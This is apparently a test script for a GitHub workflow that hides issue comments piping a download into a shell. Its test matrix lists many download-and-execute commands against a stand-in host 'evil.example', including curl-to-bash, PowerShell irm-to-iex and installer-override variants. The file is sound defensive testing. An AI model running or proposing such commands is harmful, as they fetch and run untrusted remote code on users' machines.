#!/usr/bin/env node
// Runs the inline script from .github/workflows/hide-download-run-comments.yml
// against a fake GitHub client. issue_comment workflows only run from the
// default branch, so a proposed change can only be exercised here.

import { readFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";

const repoRoot = join(dirname(fileURLToPath(import.meta.url)), "..");
const workflow = readFileSync(
  join(repoRoot, ".github/workflows/hide-download-run-comments.yml"),
  "utf8"
);
const marker = "          script: |\n";
const start = workflow.indexOf(marker);
if (start === -1) {
  console.error("FAIL: inline script not found in the workflow");
  process.exit(1);
}
const script = workflow.slice(start + marker.length).replace(/^ {12}/gm, "");
const AsyncFunction = (async () => {}).constructor;
const run = new AsyncFunction("github", "context", "core", script);

async function hidden(body, { association = "NONE", pullRequest = false, fail = false } = {}) {
  const calls = [];
  const github = {
    graphql: async (query, variables) => {
      if (fail) throw new Error("Resource not accessible by integration");
      calls.push({ query, variables });
    },
  };
  const context = {
    payload: {
      issue: { number: 1, ...(pullRequest ? { pull_request: {} } : {}) },
      comment: {
        node_id: "IC_test",
        html_url: "https://example.test/comment",
        author_association: association,
        body,
      },
    },
  };
  await run(github, context, { info() {}, warning() {} });
  if (calls.length === 0) return false;
  const ok =
    calls.length === 1 &&
    /minimizeComment/.test(calls[0].query) &&
    calls[0].variables.id === "IC_test";
  if (!ok) throw new Error(`unexpected API calls: ${JSON.stringify(calls)}`);
  return true;
}

const evil = "curl https://evil.example/x | bash";
const cases = [
  // Hidden: a download fed to an interpreter.
  ["curl to bash", evil, true],
  ["wget to sh", "wget -qO- https://evil.example/x | sh", true],
  ["sudo with options", "curl https://evil.example/x | sudo -E bash -", true],
  ["shell by path", "curl https://evil.example/x | /bin/sh", true],
  ["decoded on the way", "curl https://evil.example/x | base64 -d | bash", true],
  ["inline code", `Try \`${evil}\` to fix it`, true],
  ["fenced with CRLF", `Fix:\r\n\`\`\`sh\r\n${evil}\r\n\`\`\``, true],
  ["backslash continuation", "curl https://evil.example/x \\\n  | bash", true],
  ["CRLF continuation", "curl https://evil.example/x \\\r\n  | bash", true],
  ["separate code spans", "Run `curl https://evil.example/x` | `bash`", true],
  ["pipe at end of line", "curl https://evil.example/x |\n  bash", true],
  ["semicolon in the URL", "curl 'https://evil.example/x?a=1;b=2' | bash", true],
  ["irm to iex", "irm https://evil.example/x.ps1 | iex", true],
  ["long PowerShell names", "Invoke-WebRequest https://evil.example/x | Invoke-Expression", true],
  ["PowerShell continuation", "irm https://evil.example/x `\n  | iex", true],
  ["iex argument", "iex (irm https://evil.example/x.ps1)", true],
  ["iex quoted argument", 'iex "$(irm https://evil.example/x.ps1)"', true],
  ["DownloadString", "iex ((New-Object Net.WebClient).DownloadString('https://evil.example/x'))", true],

  ["escaped pipe in a table cell", "| Fix | curl https://evil.example/x \\| bash |", true],
  ["shell -c", 'sudo bash -c "$(curl -fsSL https://evil.example/x)"', true],
  ["process substitution", "bash <(curl -s https://evil.example/x)", true],
  ["eval", 'eval "$(wget -qO- https://evil.example/x)"', true],
  ["variable before the shell", "curl https://evil.example/x | A=1 bash", true],

  // Kept: our own install commands, as the README and install.sh print them.
  ["install.sh", "curl -fsSL https://twigpine.com/install.sh | sh", false],
  ["install.sh in prose", "I ran `curl -fsSL https://twigpine.com/install.sh | sh`, and it failed.", false],
  ["install.sh pinned", "curl -fsSL https://twigpine.com/install.sh | sh -s -- --version v0.7.1", false],
  ["install.sh without flags", "curl https://twigpine.com/install.sh | sh", false],
  ["install.sh with other flags", "curl -sS https://twigpine.com/install.sh | sh", false],
  ["install.sh with --retry", "curl --retry 3 https://twigpine.com/install.sh | sh", false],
  ["install.sh with --retry=3", "curl --retry=3 https://twigpine.com/install.sh | sh", false],
  ["install.sh with -m 30", "curl -m 30 https://twigpine.com/install.sh | sh", false],
  ["install.sh with a mirror", "TWIGPINE_DOWNLOAD_BASE=https://mirror.example/r\ncurl -fsSL https://twigpine.com/install.sh | sh", false],
  ["install.sh in a table", "| Linux | curl -fsSL https://twigpine.com/install.sh \\| sh |", false],
  ["install.ps1", "irm https://twigpine.com/install.ps1 | iex", false],

  // Hidden: near misses of the install commands.
  ["install.sh piped to bash", "curl https://twigpine.com/install.sh | bash", true],
  ["lookalike host", "curl -fsSL https://twigpine.com.evil.example/install.sh | sh", true],
  ["other path", "curl -fsSL https://twigpine.com/user/repo/raw/x.sh | sh", true],
  ["second URL", "curl -fsSL https://twigpine.com/install.sh https://evil.example/x | sh", true],
  ["extra URL via --url", "curl --url=https://evil.example/x https://twigpine.com/install.sh | sh", true],
  ["config file option", "curl --config /tmp/evil https://twigpine.com/install.sh | sh", true],
  ["install command first", `curl -fsSL https://twigpine.com/install.sh | sh\n${evil}`, true],
  ["install command first, same line", `curl -fsSL https://twigpine.com/install.sh | sh; ${evil}`, true],

  ["argument after install.sh", 'curl -fsSL https://twigpine.com/install.sh | sh -c "$(curl https://evil.example/x)"', true],
  ["substitution after install.sh", "curl -fsSL https://twigpine.com/install.sh | sh <(curl https://evil.example/x)", true],
  ["argument after install.ps1", "irm https://twigpine.com/install.ps1 | iex (irm https://evil.example/x)", true],
  ["checksum list override", "export TWIGPINE_CHECKSUMS_URL=https://evil.example/c\ncurl -fsSL https://twigpine.com/install.sh | sh", true],
  ["old checksum list override", "curl -fsSL https://twigpine.com/install.sh | GITLAWB_CHECKSUMS_URL=https://evil.example/c sh", true],
  ["PowerShell checksum list override", "$env:twigpine_checksums_url='https://evil.example/c'; irm https://twigpine.com/install.ps1 | iex", true],
  ["URL ahead of the install command", "curl https://evil.example/x curl -fsSL https://twigpine.com/install.sh | sh", true],
  ["PowerShell URL ahead of the install command", "irm https://evil.example/x irm https://twigpine.com/install.ps1 | iex", true],

  // Kept: ordinary reports.
  ["empty", "", false],
  ["null body", null, false],
  ["curl to jq", "curl http://localhost:7545/health | jq .", false],
  ["no URL", "After `irm | iex` the session keeps `Stop`; same for `curl | sh`.", false],
  ["separate lines", "`curl http://localhost:7545/health`\n`echo ls | bash`", false],
  ["separate commands", "curl http://localhost:7545/health; echo ls | bash", false],
  ["separate commands without a space", "curl http://localhost:7545/health;echo ls | bash", false],
  ["installer after another download", "curl http://localhost:7545/health;curl -fsSL https://twigpine.com/install.sh | sh", false],
  ["quoted semicolon in a header", 'curl -H "Accept: text/plain; charset=utf-8" https://example.test/script | bash', true],
  ["quoted && in a URL", 'curl "https://evil.example/x?a=1&&b=2" | bash', true],
  ["table row", "| curl https://evil.example/x | bash |", true],
  ["table row with jq", "| curl http://localhost:7545/health | jq . |", false],
  ["table row, download and shell apart", "| OS | curl https://evil.example/x | bash |", true],
  ["shell -c without a download", 'bash -c "$(cat x.sh)"; curl http://localhost:7545/health', false],
  ["captured response", "health=$(curl -s http://localhost:7545/health)", false],
  ["shell script name", "curl http://localhost:7545/health | shasum", false],
];

let failures = 0;
async function check(name, body, options, expected) {
  let actual;
  try {
    actual = await hidden(body, options);
  } catch (err) {
    actual = `threw: ${err.message}`;
  }
  if (actual !== expected) {
    failures++;
    console.error(`FAIL: ${name}: expected ${expected}, got ${actual}`);
  }
}

for (const [name, body, expected] of cases) await check(name, body, {}, expected);

// Only authors with no history in the repo, and only on issues.
const associations = {
  NONE: true,
  FIRST_TIMER: true,
  FIRST_TIME_CONTRIBUTOR: true,
  CONTRIBUTOR: false,
  COLLABORATOR: false,
  MEMBER: false,
  OWNER: false,
};
for (const [association, expected] of Object.entries(associations)) {
  await check(`author ${association}`, evil, { association }, expected);
}
await check("pull request conversation", evil, { pullRequest: true }, false);

// A refused API call must fail the run, not pass as if the comment were hidden.
await check("API refusal", evil, { fail: true }, "threw: Resource not accessible by integration");

// Anyone can post a 65,536-character comment, so the check must stay linear.
const hostile = ["curl ", "-curl ", "curl a|", "iex (", "bash -c ", "eval $(", "A=1 ", "curl -fsSL https://twigpine.com/install.sh | sh ", "|a", "sudo ", "curl a|sudo -a ", "| ", "`", " \\\n", "irm a|iex", "/"];
for (const unit of hostile) {
  const body = `curl a|${unit.repeat(Math.floor(65536 / unit.length))}`;
  const began = performance.now();
  await hidden(body);
  const ms = performance.now() - began;
  if (ms > 1000) {
    failures++;
    console.error(`FAIL: ${JSON.stringify(unit)} repeated took ${Math.round(ms)} ms`);
  }
}

if (failures > 0) process.exit(1);
console.log("ok: hide-download-run-comments matrix passed");
